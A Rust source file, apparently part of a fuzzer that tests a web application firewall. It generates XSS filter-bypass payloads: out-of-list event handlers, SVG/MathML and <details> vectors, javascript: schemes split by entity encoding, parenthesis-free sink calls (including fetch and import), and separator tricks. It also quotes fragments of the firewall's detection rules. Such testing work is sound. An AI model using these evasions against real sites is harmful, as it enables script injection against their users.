// SPDX-FileCopyrightText: 2026 0x00spor3
// SPDX-License-Identifier: Apache-2.0

//! The XSS mutators of PR-6a, in the priority order fixed by the PR-0 spike (plan §2.3):
//! X1 → X3 → X2 → X5 → X4 → X7 → X6. Every one works on an HTML token stream
//! ([`crate::html_lex`]) and only ever acts at token boundaries, so it never enters the
//! application's attribute value, a comment, or the raw text of a `<script>` (see
//! [`crate::mutator`]).
//!
//! After the M2 family-3/4 fixes the real WAF already blocks the PR-0 candidates, so the
//! forms here are the variants the plan explicitly leaves to the fuzzer (`§2.3`
//! "Restano al fuzzer"); the original PR-0 bypasses are reproduced on the ablated XSS
//! fixtures (`tests/mutators_xss.rs`, `tests/ablated.rs`).
//!
//! Assumptions (plan §2.3, decision 2026-12-01): the target is always an HTML5 browser,
//! which is NOT an assumption ([`Backend::None`]) and enters the PR gate. A legacy /
//! non-standard behaviour (legacy URL attributes) is [`Backend::LegacyBrowser`] and stays
//! out of the gate. Some handlers need a user gesture (click, toggle); that is recorded
//! per point ([`Mutator::interaction`]) so PR-6b's gate can decide whether to count them.
//! A channel move (X7) reuses the S10 machinery, including the per-encoding / per-channel
//! assumption of PR-5a ([`super::move_assumption`]).

use crate::html_lex::{js_view, javascript_scheme_end, lex, Kind, LexContext, Token};

use super::sqli::{channel_targets, is_value_channel};
use super::{Backend, Html, Interaction, Mutator, Point, Semantics, Status, Subject};

/// The PR-6a XSS mutators, in priority order (X1, X3, X2, X5, X4, X7), then X6. X6 is
/// neutralized by the normalizer: restricting a run to it is the non-regression check.
pub fn xss_mutators() -> Vec<Box<dyn Mutator<Html>>> {
    vec![
        Box::new(x1_event_handler()),
        Box::new(x3_alt_vector()),
        Box::new(x2_no_paren_call()),
        Box::new(x5_scheme_obfuscation()),
        Box::new(x4_separator()),
        Box::new(x7_channel()),
        Box::new(x6_midtoken()),
    ]
}

pub fn x1_event_handler() -> EventHandler {
    EventHandler
}
pub fn x3_alt_vector() -> AltVector {
    AltVector
}
pub fn x2_no_paren_call() -> NoParenCall {
    NoParenCall
}
pub fn x5_scheme_obfuscation() -> SchemeObfuscation {
    SchemeObfuscation
}
pub fn x4_separator() -> Separator {
    Separator
}
pub fn x7_channel() -> HtmlChannelMove {
    HtmlChannelMove
}
pub fn x6_midtoken() -> MidToken {
    MidToken
}

type HtmlSubject = Subject<Html>;

/// Out-of-list event handlers: real handler names the `xss-event-handler` LIST branch
/// does NOT contain (`\bon(?:error|load|click|…)` — these are not among them), so a
/// handler-bearing tag the tag-walk branch cannot parse becomes a bypass. What each one
/// needs to fire is in [`HANDLER_TRIGGERS`]: not all of them fire on load.
pub const OUT_OF_LIST_HANDLERS: &[&str] =
    &["onpageshow", "onfocusin", "onloadstart", "ontouchstart", "onbegin", "onhashchange", "onunload"];

/// What each handler needs to fire, with the browser behaviour behind the label, under
/// its natural trigger setup (see [`Interaction`]). The out-of-list handlers X1 produces
/// come first; then the in-list handlers the seeds carry, which `fill-name` and the
/// trigger-preserving forms inherit. A handler not listed here is reported
/// [`Interaction::None`].
pub const HANDLER_TRIGGERS: &[(&str, Interaction, &str)] = &[
    ("onpageshow", Interaction::None, "pageshow is dispatched on <body>/window when the page is shown, right after load"),
    ("onfocusin", Interaction::None, "autofocus focuses the element at load and focusin fires (needs a focusable element; X1 does not add autofocus)"),
    ("onloadstart", Interaction::None, "loadstart fires when a media element begins fetching its source (needs <video>/<audio> with a src)"),
    ("ontouchstart", Interaction::UserGesture, "touchstart needs the user to touch the element"),
    ("onbegin", Interaction::None, "an SVG <animate>/<set> begins at document time 0, so begin fires at load"),
    ("onhashchange", Interaction::Navigation, "hashchange fires on window only when the URL fragment changes"),
    ("onunload", Interaction::Navigation, "unload fires only when the user leaves or reloads the page"),
    ("onerror", Interaction::None, "the failing resource load (src=x) dispatches error during load"),
    ("onload", Interaction::None, "load fires when the element / document finishes loading"),
    ("onfocus", Interaction::None, "autofocus focuses the element at load and focus fires"),
    ("ontoggle", Interaction::None, "a <details> parsed with `open` dispatches toggle after load"),
    ("onclick", Interaction::UserGesture, "click needs the user to click the element"),
    ("onauxclick", Interaction::UserGesture, "auxclick needs a non-primary-button click"),
    ("ondblclick", Interaction::UserGesture, "dblclick needs a double click"),
    ("onmouseover", Interaction::UserGesture, "mouseover needs the pointer to move over the element"),
];

/// Out-of-list sinks (not `alert`/`confirm`/`prompt`/`eval`, which have their own rules
/// and would hide a B0 behind a B1, plan §2.10). Used by the templating mutators.
pub const OUT_OF_LIST_SINKS: &[&str] = &["print()", "fetch(name)", "import(name)", "location=name", "top.name"];

/// Legacy / non-standard URL attributes (`Backend::LegacyBrowser`): a `javascript:`
/// scheme there executes only on an old / non-standard browser. X2's `legacy-url-attr`
/// uses `lowsrc` on `<img>`, the attribute those browsers fetched for an image at render
/// (`background` belongs on `<body>`/`<table>`, not `<img>`).
pub(crate) const LEGACY_URL_ATTRS: &[&str] = &["lowsrc", "dynsrc", "background", "code", "codebase"];

/// The label of a handler name ([`HANDLER_TRIGGERS`]; [`Interaction::None`] if unlisted).
pub fn handler_interaction(name: &str) -> Interaction {
    HANDLER_TRIGGERS
        .iter()
        .find(|(h, _, _)| name.eq_ignore_ascii_case(h))
        .map_or(Interaction::None, |&(_, i, _)| i)
}

/// The label a payload carries on its own: that of its first handler in attribute-name
/// position, [`Interaction::None`] without one (a `javascript:` URL value: what runs it
/// is where the APPLICATION reflects the URL, which the payload does not say). Used by the
/// forms that keep the seed's trigger (X1 `fill-name`, X2's call rewrites, X4, X5, X6, X7).
pub fn payload_interaction(s: &HtmlSubject) -> Interaction {
    handler_positions(&s.tokens).first().map_or(Interaction::None, |&at| handler_interaction(&s.tokens[at].text))
}

/// An attribute name that looks like an event handler (`on` + ASCII letters, len ≥ 3).
pub(crate) fn is_handler_name(s: &str) -> bool {
    let b = s.as_bytes();
    b.len() >= 3 && b[0].eq_ignore_ascii_case(&b'o') && b[1].eq_ignore_ascii_case(&b'n') && b[2..].iter().all(u8::is_ascii_alphabetic)
}

/// Whether token `at` is an attribute name sitting in attribute-NAME position (preceded,
/// skipping nothing, by tag whitespace / a slash / the tag name / the application's value
/// tail — never the value side of an `=`).
fn in_name_position(tokens: &[Token], at: usize) -> bool {
    tokens[at].kind == Kind::AttrName
        && matches!(
            tokens.get(at.wrapping_sub(1)).map(|t| t.kind),
            None | Some(Kind::TagWhitespace)
                | Some(Kind::Slash)
                | Some(Kind::TagOpen)
                | Some(Kind::AttrValueTail { .. })
        )
}

/// Indices of the handler attribute names in name position.
pub(crate) fn handler_positions(tokens: &[Token]) -> Vec<usize> {
    (0..tokens.len()).filter(|&i| in_name_position(tokens, i) && is_handler_name(&tokens[i].text)).collect()
}

/// Splice `new` in place of `tokens[start..end]`.
/// The subject `s` with `tokens`, RE-LEXED in its context (PR-6b): a mutation splices
/// text into tokens (an entity into a text token, a `<x>` into a name), which renders
/// losslessly but is not always the stream the lexer would produce. The engine needs the
/// canonical one: the shrinking's token pass, the token deletions of a finding and
/// `--replay` all work on `lex(payload, context)`. The SQL mutators always splice
/// already-lexed forms, so they need no such step.
fn canonical(s: &HtmlSubject, tokens: Vec<Token>) -> HtmlSubject {
    let text = crate::html_lex::render(&tokens);
    s.with_tokens(lex(&text, s.context))
}

fn splice(tokens: &[Token], start: usize, end: usize, new: Vec<Token>) -> Vec<Token> {
    let mut out = Vec::with_capacity(tokens.len() + new.len());
    out.extend_from_slice(&tokens[..start]);
    out.extend(new);
    out.extend_from_slice(&tokens[end..]);
    out
}

/// The value token right after a handler's `=` (so a vector mutator can reuse the sink),
/// unquoted or quoted, as text with the quotes stripped. `None` when there is none.
fn handler_value(tokens: &[Token], handler_at: usize) -> Option<String> {
    let eq = handler_at + 1;
    if tokens.get(eq).map(|t| t.kind) != Some(Kind::Eq) {
        return None;
    }
    match tokens.get(eq + 1) {
        Some(t) if t.kind == Kind::AttrValueUnq => Some(t.text.clone()),
        Some(t) if matches!(t.kind, Kind::AttrValueDq { closed: true } | Kind::AttrValueSq { closed: true }) => {
            Some(t.text[1..t.text.len() - 1].to_string())
        }
        _ => None,
    }
}

// ── X1 · alternative / out-of-list event handlers ────────────────────────────────

/// X1 — swap an inline event handler for an out-of-list name, or insert a filler
/// attribute whose name holds a char outside the rule's attribute-name class, so the
/// `xss-event-handler` tag-walk cannot reach the handler. Both keep the tag well-formed
/// (no new unterminated region). Works on a tag in the HTML body AND, with no tag at all,
/// on a handler injected by an attribute-context breakout seed (the handler is already
/// after the value tail).
///
/// Forms: one per out-of-list handler name (`onpageshow`, `onfocusin`, …) that differs
/// from the current one, plus `fill-name` (insert `x?y` before the handler's attribute),
/// plus the two TOKENIZER-DIVERGENCE forms of PR-6b (plan §2.3, X1 residual 3), which keep
/// the handler live for the HTML5 tokenizer while a reader that pairs quotes naively, or
/// ends a tag at the first `>`, would hide it:
/// - `quote-in-unquoted`: a `"` appended to the UNQUOTED value right before the handler
///   (`<img src=x" onerror=…>`): HTML5 keeps the quote inside the value (a parse error,
///   `unexpected-character-in-unquoted-attribute-value`, then it is appended), so no
///   quoted region starts and the handler stays an attribute;
/// - `quote-reclose`: a filler attribute whose quoted value OPENS and CLOSES inside the
///   payload and holds the other quote and a `>` (`<img src=x z="'>" onerror=…>`): the
///   tokenizer consumes the whole quoted value, `'` and `>` included, and the handler
///   follows it. A region opened and closed inside the payload is allowed by the precise
///   rule (d) ([`crate::html_lex::ends_open`]).
///
/// Assumption: browser ([`Backend::None`]); interaction depends on the resulting handler
/// (the swaps write a new one; `fill-name` and the divergence forms keep it).
pub struct EventHandler;

/// The filler of `quote-reclose`: a quoted value holding the other quote and `>`.
const RECLOSE_VALUE: &str = "\"'>\"";

impl Mutator<Html> for EventHandler {
    fn id(&self) -> &'static str {
        "x1-event-handler"
    }
    fn forms(&self) -> Vec<&'static str> {
        OUT_OF_LIST_HANDLERS.iter().copied().chain(["fill-name", "quote-in-unquoted", "quote-reclose"]).collect()
    }
    fn modules(&self) -> &'static [&'static str] {
        &["xss"]
    }
    fn backend(&self) -> Backend {
        Backend::None
    }
    fn preserves_semantics(&self) -> bool {
        true
    }
    /// A swap form is labelled by the handler it writes ([`HANDLER_TRIGGERS`]);
    /// `fill-name` and the divergence forms keep the handler they act next to, so they
    /// inherit that handler's label.
    fn interaction(&self, s: &HtmlSubject, p: &Point) -> Interaction {
        if matches!(p.form, "fill-name" | "quote-in-unquoted" | "quote-reclose") {
            handler_interaction(&s.tokens[p.at].text)
        } else {
            handler_interaction(p.form)
        }
    }
    fn points(&self, s: &HtmlSubject) -> Vec<Point> {
        let mut out = Vec::new();
        for at in handler_positions(&s.tokens) {
            for &h in OUT_OF_LIST_HANDLERS {
                if !s.tokens[at].text.eq_ignore_ascii_case(h) {
                    out.push(Point { at, form: h, backend: Backend::None, semantics: Semantics::Exact });
                }
            }
            // `fill-name`: only once per handler (the preceding attr is not already the filler).
            let prev_name = at.checked_sub(2).and_then(|i| (s.tokens.get(i)?.kind == Kind::AttrName).then(|| &s.tokens[i].text));
            if prev_name.map(String::as_str) != Some("x?y") {
                out.push(Point { at, form: "fill-name", backend: Backend::None, semantics: Semantics::Exact });
            }
            // `quote-in-unquoted`: the attribute right before has an unquoted value that
            // does not already end with the quote (offered once).
            let unquoted_before = at >= 2
                && s.tokens[at - 1].kind == Kind::TagWhitespace
                && s.tokens[at - 2].kind == Kind::AttrValueUnq
                && !s.tokens[at - 2].text.ends_with('"');
            if unquoted_before {
                out.push(Point { at, form: "quote-in-unquoted", backend: Backend::None, semantics: Semantics::Exact });
            }
            // `quote-reclose`: once per handler (the filler is not already right before it).
            let filled = at >= 2 && s.tokens[at - 2].text == RECLOSE_VALUE;
            if !filled {
                out.push(Point { at, form: "quote-reclose", backend: Backend::None, semantics: Semantics::Exact });
            }
        }
        out
    }
    fn apply(&self, s: &HtmlSubject, p: &Point) -> HtmlSubject {
        let new = if p.form == "fill-name" {
            // Insert `x?y ` just before the handler's attribute.
            splice(
                &s.tokens,
                p.at,
                p.at,
                vec![Token::new(Kind::AttrName, "x?y"), Token::new(Kind::TagWhitespace, " ")],
            )
        } else if p.form == "quote-in-unquoted" {
            // `src=x` → `src=x"` (the value right before the handler).
            let v = &s.tokens[p.at - 2];
            splice(&s.tokens, p.at - 2, p.at - 1, vec![Token::new(Kind::AttrValueUnq, format!("{}\"", v.text))])
        } else if p.form == "quote-reclose" {
            // Insert `z="'>" ` just before the handler's attribute.
            splice(
                &s.tokens,
                p.at,
                p.at,
                vec![
                    Token::new(Kind::AttrName, "z"),
                    Token::new(Kind::Eq, "="),
                    Token::new(Kind::AttrValueDq { closed: true }, RECLOSE_VALUE),
                    Token::new(Kind::TagWhitespace, " "),
                ],
            )
        } else {
            splice(&s.tokens, p.at, p.at + 1, vec![Token::new(Kind::AttrName, p.form)])
        };
        canonical(s, new)
    }
}

// ── X3 · alternative tags and vectors ────────────────────────────────────────────

/// X3 — rebuild the first handler-bearing element as an alternative vector carrying the
/// same sink (plan §2.3): `<details open ontoggle=…>`, `<svg><a><animate
/// attributeName=href values=javascript:…>` (no paren), `<math><a xlink:href=…>`. Only
/// offered when the sink can be read from the element, so the attack is preserved
/// (semantics attack-equivalent — a different element, same capability). The templates
/// are lexed, so the output is always well-formed. Combined with X1 in a search (plan).
pub struct AltVector;

const X3_FORMS: &[&str] = &["details-ontoggle", "svg-animate-values", "math-xlink"];

impl AltVector {
    /// The first element `<tag … handler=SINK …>`: `(start, end, sink)` where `start` is
    /// the `TagOpen`, `end` is one past its `TagEnd`, `sink` the handler value.
    fn element(tokens: &[Token]) -> Option<(usize, usize, String)> {
        let start = tokens.iter().position(|t| t.kind == Kind::TagOpen)?;
        let end = tokens[start..].iter().position(|t| t.kind == Kind::TagEnd).map(|r| start + r + 1)?;
        let handler = handler_positions(&tokens[start..end]).first().map(|&i| start + i)?;
        let sink = handler_value(tokens, handler)?;
        Some((start, end, sink))
    }

    fn template(form: &str, sink: &str) -> String {
        match form {
            "details-ontoggle" => format!("<details open ontoggle={sink}>"),
            // `values=` sets the href attribute of the parent; no parentheses in the sink.
            "svg-animate-values" => {
                let scheme_sink = sink.strip_prefix("javascript:").map_or_else(|| format!("javascript:{sink}"), |_| sink.to_string());
                format!("<svg><a><animate attributeName=href values={scheme_sink} /><text>x</text></a></svg>")
            }
            "math-xlink" => {
                let scheme_sink = sink.strip_prefix("javascript:").map_or_else(|| format!("javascript:{sink}"), |_| sink.to_string());
                format!("<math><a xlink:href={scheme_sink}>x</a></math>")
            }
            other => unreachable!("unknown X3 form {other}"),
        }
    }

    fn interaction_of(form: &str) -> Interaction {
        X3_TRIGGERS.iter().find(|(f, _, _)| *f == form).map(|&(_, i, _)| i).expect("every X3 form is labelled")
    }
}

/// What each X3 vector needs to run, with the browser behaviour behind the label.
pub const X3_TRIGGERS: &[(&str, Interaction, &str)] = &[
    ("details-ontoggle", Interaction::None, "the template sets `open`: a <details> parsed open dispatches toggle after load"),
    ("svg-animate-values", Interaction::UserGesture, "<animate> sets the parent <a>'s href to the javascript: URL; it runs when the link is clicked"),
    ("math-xlink", Interaction::UserGesture, "the MathML <a xlink:href=javascript:…> link runs only when clicked"),
];

impl Mutator<Html> for AltVector {
    fn id(&self) -> &'static str {
        "x3-alt-vector"
    }
    fn forms(&self) -> Vec<&'static str> {
        X3_FORMS.to_vec()
    }
    fn modules(&self) -> &'static [&'static str] {
        &["xss"]
    }
    fn backend(&self) -> Backend {
        Backend::None
    }
    fn preserves_semantics(&self) -> bool {
        false
    }
    fn interaction(&self, _s: &HtmlSubject, p: &Point) -> Interaction {
        Self::interaction_of(p.form)
    }
    fn points(&self, s: &HtmlSubject) -> Vec<Point> {
        match Self::element(&s.tokens) {
            Some((start, _, _)) => X3_FORMS
                .iter()
                .map(|&form| Point { at: start, form, backend: Backend::None, semantics: Semantics::AttackEquivalent })
                .collect(),
            None => Vec::new(),
        }
    }
    fn apply(&self, s: &HtmlSubject, p: &Point) -> HtmlSubject {
        let (start, end, sink) = Self::element(&s.tokens).expect("point from points()");
        let template = lex(&Self::template(p.form, &sink), LexContext::HtmlBody);
        canonical(s, splice(&s.tokens, start, end, template))
    }
}

// ── X2 · sink call without parentheses / out-of-list URL attribute ───────────────

/// X2 — a JS sink invoked without `(` directly after the name, and `javascript:` in
/// forms the `xss-javascript-proto` call branch misses (plan §2.3): a tagged template
/// (`alert\`1\``), bracket access WITHOUT a call (PR-6b: `top['alert']\`1\``, and for an
/// assignment sink `top['location']=name` — no `(` anywhere), a space + bare identifier
/// right after the scheme (`javascript: name`), and the scheme as the value of a legacy
/// URL attribute (`<img lowsrc=javascript:…>`, [`Backend::LegacyBrowser`]).
///
/// Operates on a `url`-context value or a body `Text` token that carries a
/// `javascript:` scheme or a bare sink call — never inside an opaque attribute value.
pub struct NoParenCall;

pub const X2_FORMS: &[&str] = &["backtick", "bracket", "scheme-space-ident", "legacy-url-attr"];

impl NoParenCall {
    /// Indices of the text-ish tokens X2 may rewrite (body text or the whole value in a
    /// URL context), excluding opaque regions.
    fn targets(s: &HtmlSubject) -> Vec<usize> {
        (0..s.tokens.len())
            .filter(|&i| {
                let t = &s.tokens[i];
                !t.kind.is_opaque() && matches!(t.kind, Kind::Text | Kind::Other)
            })
            .filter(|&i| {
                let txt = &s.tokens[i].text;
                javascript_scheme_end(txt).is_some() || call_span(txt).is_some()
            })
            .collect()
    }
}

/// `Some((ident_start, ident_end))` for the FIRST bare assignment `ident = …` in `txt` (an
/// assignment sink such as `location=name`): an identifier not preceded by `.` and followed
/// by a single `=` (not `==`, not `=>`). Through the JS view, so a string is never split.
fn assign_span(txt: &str) -> Option<(usize, usize)> {
    let toks = js_view(txt);
    let mut off = 0usize;
    let mut offs = Vec::with_capacity(toks.len());
    for t in &toks {
        offs.push(off);
        off += t.text.len();
    }
    let text = |k: usize| toks.get(k).map(|t| t.text.as_str());
    (0..toks.len())
        .find(|&k| {
            toks[k].kind == crate::html_lex::JsKind::Ident
                && text(k + 1) == Some("=")
                && !matches!(text(k + 2), Some("=" | ">"))
                && (k == 0 || text(k - 1) != Some("."))
        })
        .map(|k| (offs[k], offs[k] + toks[k].text.len()))
}

/// The bracket form of `ident`, given the text right before it: a member `obj.ident` →
/// `obj['ident']` (the dot dropped), a bare identifier → `top['ident']`.
fn bracket_access<'a>(before: &'a str, ident: &str) -> (&'a str, String) {
    match before.strip_suffix('.') {
        Some(head) => (head, format!("['{ident}']")),
        None => (before, format!("top['{ident}']")),
    }
}

/// `Some((ident_start, open_paren, close_paren))` for the FIRST `ident(` … `)` call in
/// `txt` (a sink invoked with parentheses), using the JS view so a string is never split.
fn call_span(txt: &str) -> Option<(usize, usize, usize)> {
    let toks = js_view(txt);
    let mut off = 0usize;
    let mut offs = Vec::with_capacity(toks.len());
    for t in &toks {
        offs.push(off);
        off += t.text.len();
    }
    for k in 0..toks.len() {
        if toks[k].kind == crate::html_lex::JsKind::Ident
            && toks.get(k + 1).map(|t| t.text.as_str()) == Some("(")
        {
            // find the matching close paren
            let mut depth = 0i32;
            for j in (k + 1)..toks.len() {
                match toks[j].text.as_str() {
                    "(" => depth += 1,
                    ")" => {
                        depth -= 1;
                        if depth == 0 {
                            return Some((offs[k], offs[k + 1], offs[j]));
                        }
                    }
                    _ => {}
                }
            }
        }
    }
    None
}

impl Mutator<Html> for NoParenCall {
    fn id(&self) -> &'static str {
        "x2-no-paren-call"
    }
    fn forms(&self) -> Vec<&'static str> {
        vec!["backtick", "bracket", "scheme-space-ident", "legacy-url-attr"]
    }
    fn modules(&self) -> &'static [&'static str] {
        &["xss"]
    }
    fn backend(&self) -> Backend {
        Backend::LegacyBrowser
    }
    fn preserves_semantics(&self) -> bool {
        false
    }
    /// `legacy-url-attr`: the legacy browsers that honour `<img lowsrc>` fetch it at
    /// render, so it runs on load (under [`Backend::LegacyBrowser`]). The call rewrites
    /// only change the call syntax, not the trigger: they inherit the payload's own label
    /// ([`payload_interaction`]).
    fn interaction(&self, s: &HtmlSubject, p: &Point) -> Interaction {
        if p.form == "legacy-url-attr" {
            Interaction::None
        } else {
            payload_interaction(s)
        }
    }
    fn points(&self, s: &HtmlSubject) -> Vec<Point> {
        let mut out = Vec::new();
        for at in Self::targets(s) {
            let txt = &s.tokens[at].text;
            let has_call = call_span(txt).is_some();
            let has_scheme = javascript_scheme_end(txt).is_some();
            if has_call {
                out.push(Point { at, form: "backtick", backend: Backend::None, semantics: Semantics::AttackEquivalent });
            }
            if has_call || assign_span(txt).is_some() {
                out.push(Point { at, form: "bracket", backend: Backend::None, semantics: Semantics::AttackEquivalent });
            }
            if has_scheme {
                out.push(Point { at, form: "scheme-space-ident", backend: Backend::None, semantics: Semantics::AttackEquivalent });
                out.push(Point { at, form: "legacy-url-attr", backend: Backend::LegacyBrowser, semantics: Semantics::AttackEquivalent });
            }
        }
        out
    }
    fn apply(&self, s: &HtmlSubject, p: &Point) -> HtmlSubject {
        let txt = s.tokens[p.at].text.clone();
        let new_text = match p.form {
            "backtick" => {
                // `ident(ARGS)` → ``ident`ARGS` `` (tagged template; no `(` after the name).
                if let Some((istart, open, close)) = call_span(&txt) {
                    let ident = &txt[istart..open];
                    let args = &txt[open + 1..close];
                    format!("{}{}`{}`{}", &txt[..istart], ident, args, &txt[close + 1..])
                } else {
                    txt.clone()
                }
            }
            "bracket" => {
                // Bracket access with NO call parentheses: `ident(ARGS)` → the bracketed
                // member as a tagged template (`top['ident']`ARGS``), else an assignment
                // target `ident=…` → `top['ident']=…`.
                if let Some((istart, open, close)) = call_span(&txt) {
                    let (head, access) = bracket_access(&txt[..istart], &txt[istart..open]);
                    format!("{head}{access}`{}`{}", &txt[open + 1..close], &txt[close + 1..])
                } else if let Some((istart, iend)) = assign_span(&txt) {
                    let (head, access) = bracket_access(&txt[..istart], &txt[istart..iend]);
                    format!("{head}{access}{}", &txt[iend..])
                } else {
                    txt.clone()
                }
            }
            "scheme-space-ident" => {
                // `javascript:BODY` → `javascript: BODY` (space + bare identifier start).
                if let Some(end) = javascript_scheme_end(&txt) {
                    format!("{} {}", &txt[..end], &txt[end..])
                } else {
                    txt.clone()
                }
            }
            "legacy-url-attr" => {
                // Wrap the scheme value in a legacy URL attribute of a tag.
                format!("<img {}={}>", LEGACY_URL_ATTRS[0], txt)
            }
            other => unreachable!("unknown X2 form {other}"),
        };
        // `legacy-url-attr` produces a tag, so re-lex; the others keep a text token.
        if p.form == "legacy-url-attr" {
            canonical(s, splice(&s.tokens, p.at, p.at + 1, lex(&new_text, LexContext::HtmlBody)))
        } else {
            canonical(s, splice(&s.tokens, p.at, p.at + 1, vec![Token::new(s.tokens[p.at].kind, new_text)]))
        }
    }
}

// ── X5 · scheme / sink obfuscation via HTML entities ─────────────────────────────

/// X5 — replace a character of a `javascript:` scheme or of a sink call with an HTML
/// entity the browser decodes IN THAT CONTEXT (plan §2.3): a numeric entity for a scheme
/// letter (`javas&#99;ript:`), a named entity for a call paren (`confirm&lpar;1&rpar;`).
/// NEVER the five structural entities (`&lt;` `&gt;` `&amp;` `&quot;` `&apos;`): those do
/// not break out of an attribute and the normalizer leaves them alone.
///
/// The normalizer's derived entity channel decodes these, so on the REAL WAF X5 is
/// caught; against a WAF WITHOUT that channel (the ablated oracle with the entity switch
/// off) X5 is a real bypass — which is exactly what the plan's criterion checks. Operates
/// on body / URL-context text only (never inside an opaque attribute value).
pub struct SchemeObfuscation;

pub const X5_FORMS: &[&str] = &["scheme-dec", "scheme-hex", "paren-named"];

impl SchemeObfuscation {
    fn targets(s: &HtmlSubject) -> Vec<usize> {
        (0..s.tokens.len())
            .filter(|&i| !s.tokens[i].kind.is_opaque() && matches!(s.tokens[i].kind, Kind::Text | Kind::Other))
            .collect()
    }

    /// Byte offset of the `c` of a `javascript` scheme (index 5: `java s c ript`), the
    /// letter X5 encodes (`javas&#99;ript:`). `None` when there is no scheme.
    fn scheme_letter(txt: &str) -> Option<usize> {
        let b = txt.as_bytes();
        let last = b.len().checked_sub(10)?;
        (0..=last).find(|&i| b[i..i + 10].eq_ignore_ascii_case(b"javascript")).map(|i| i + 5)
    }

    fn paren_offset(txt: &str) -> Option<usize> {
        call_span(txt).map(|(_, open, _)| open)
    }
}

impl Mutator<Html> for SchemeObfuscation {
    fn id(&self) -> &'static str {
        "x5-scheme-obfuscation"
    }
    fn forms(&self) -> Vec<&'static str> {
        vec!["scheme-dec", "scheme-hex", "paren-named"]
    }
    fn modules(&self) -> &'static [&'static str] {
        &["xss"]
    }
    fn backend(&self) -> Backend {
        Backend::None
    }
    fn preserves_semantics(&self) -> bool {
        true
    }
    /// Keeps the seed's trigger: the label of the payload's own handler.
    fn interaction(&self, s: &HtmlSubject, _p: &Point) -> Interaction {
        payload_interaction(s)
    }
    fn points(&self, s: &HtmlSubject) -> Vec<Point> {
        let mut out = Vec::new();
        for at in Self::targets(s) {
            let txt = &s.tokens[at].text;
            if Self::scheme_letter(txt).is_some() {
                out.push(Point { at, form: "scheme-dec", backend: Backend::None, semantics: Semantics::Exact });
                out.push(Point { at, form: "scheme-hex", backend: Backend::None, semantics: Semantics::Exact });
            }
            if Self::paren_offset(txt).is_some() {
                out.push(Point { at, form: "paren-named", backend: Backend::None, semantics: Semantics::Exact });
            }
        }
        out
    }
    fn apply(&self, s: &HtmlSubject, p: &Point) -> HtmlSubject {
        let txt = s.tokens[p.at].text.clone();
        let new_text = match p.form {
            "scheme-dec" => Self::scheme_letter(&txt)
                .map_or_else(|| txt.clone(), |off| replace_char(&txt, off, &format!("&#{};", txt.as_bytes()[off]))),
            "scheme-hex" => Self::scheme_letter(&txt)
                .map_or_else(|| txt.clone(), |off| replace_char(&txt, off, &format!("&#x{:x};", txt.as_bytes()[off]))),
            "paren-named" => {
                // encode the `(` and its matching `)` as &lpar; / &rpar;.
                if let Some((_, open, close)) = call_span(&txt) {
                    let mut t = replace_char(&txt, close, "&rpar;");
                    t = replace_char(&t, open, "&lpar;");
                    t
                } else {
                    txt.clone()
                }
            }
            other => unreachable!("unknown X5 form {other}"),
        };
        canonical(s, splice(&s.tokens, p.at, p.at + 1, vec![Token::new(s.tokens[p.at].kind, new_text)]))
    }
}

/// Replace the single ASCII char at byte `off` of `txt` with `with`.
fn replace_char(txt: &str, off: usize, with: &str) -> String {
    let mut out = String::with_capacity(txt.len() + with.len());
    out.push_str(&txt[..off]);
    out.push_str(with);
    out.push_str(&txt[off + 1..]);
    out
}

// ── X4 · tag / attribute separators ──────────────────────────────────────────────

/// X4 — swap a whitespace separator inside a tag for another separator the HTML
/// tokenizer still accepts (plan §2.3): `/` between attributes (`<svg/onload=…>`), an
/// ASCII form feed (`<img src=x\x0conerror=…>`), tab or CR. The `xss-event-handler`
/// tag-walk already accepts `[\s/]`, so these are mostly non-regression; included for
/// completeness. Replacement only, so bounded.
pub struct Separator;

const X4_SEPARATORS: &[(&str, &str)] = &[("slash", "/"), ("formfeed", "\x0c"), ("tab", "\t"), ("cr", "\r")];

impl Mutator<Html> for Separator {
    fn id(&self) -> &'static str {
        "x4-separator"
    }
    fn forms(&self) -> Vec<&'static str> {
        X4_SEPARATORS.iter().map(|(form, _)| *form).collect()
    }
    fn modules(&self) -> &'static [&'static str] {
        &["xss"]
    }
    fn backend(&self) -> Backend {
        Backend::None
    }
    fn preserves_semantics(&self) -> bool {
        true
    }
    /// Keeps the seed's trigger: the label of the payload's own handler.
    fn interaction(&self, s: &HtmlSubject, _p: &Point) -> Interaction {
        payload_interaction(s)
    }
    fn points(&self, s: &HtmlSubject) -> Vec<Point> {
        let mut out = Vec::new();
        // Only whitespace INSIDE a tag the payload itself opened: the leading separator of
        // an attribute-context breakout (no `TagOpen` before it) must not be touched, or
        // replacing it with `/` would fold the value tail into one unterminated token.
        let mut in_tag = false;
        for (i, t) in s.tokens.iter().enumerate() {
            match t.kind {
                Kind::TagOpen => in_tag = true,
                Kind::TagEnd => in_tag = false,
                Kind::TagWhitespace if in_tag => {
                    for &(form, sep) in X4_SEPARATORS {
                        // Not a control separator on a payload whose handler name carries
                        // X6's control marker: see `strips_controls_conflict`.
                        if is_control(sep) && has_midtoken_control(&s.tokens) {
                            continue;
                        }
                        if t.text != sep {
                            out.push(Point { at: i, form, backend: Backend::None, semantics: Semantics::Exact });
                        }
                    }
                }
                _ => {}
            }
        }
        out
    }
    fn apply(&self, s: &HtmlSubject, p: &Point) -> HtmlSubject {
        let sep = X4_SEPARATORS.iter().find(|(f, _)| *f == p.form).expect("known form").1;
        // `/` is a slash token; a control char is still tag whitespace.
        let kind = if p.form == "slash" { Kind::Slash } else { Kind::TagWhitespace };
        canonical(s, splice(&s.tokens, p.at, p.at + 1, vec![Token::new(kind, sep)]))
    }
}

/// A non-empty text made only of C0 / DEL controls (X4's `formfeed`, `tab`, `cr`; X6's
/// `\0`).
fn is_control(text: &str) -> bool {
    !text.is_empty() && text.chars().all(|c| c.is_ascii_control())
}

/// A tag separator made only of controls (X4's `formfeed` / `tab` / `cr`, or a seed's own
/// line break): an application that strips controls glues the two sides together.
pub fn control_only_separator(tokens: &[Token]) -> bool {
    tokens.iter().any(|t| t.kind == Kind::TagWhitespace && is_control(&t.text))
}

/// A handler name broken by X6's control marker (`on\0error`).
pub fn has_midtoken_control(tokens: &[Token]) -> bool {
    let marker = X6_FORMS.iter().find(|(f, _)| *f == "midtoken-ctrl").expect("known form").1;
    tokens.iter().any(|t| t.kind == Kind::AttrName && t.text.contains(marker))
}

/// PR-6c, `strips_controls_conflict`: X6 `midtoken-ctrl` is the same attack only if the
/// APPLICATION strips control characters ([`Backend::AppStripsMarkup`]); that same
/// application also strips a control-only tag separator (X4 `formfeed` / `tab` / `cr`, or
/// a seed's own), which glues the tag to its attribute (`<img\x0csrc` → `<imgsrc`). The two
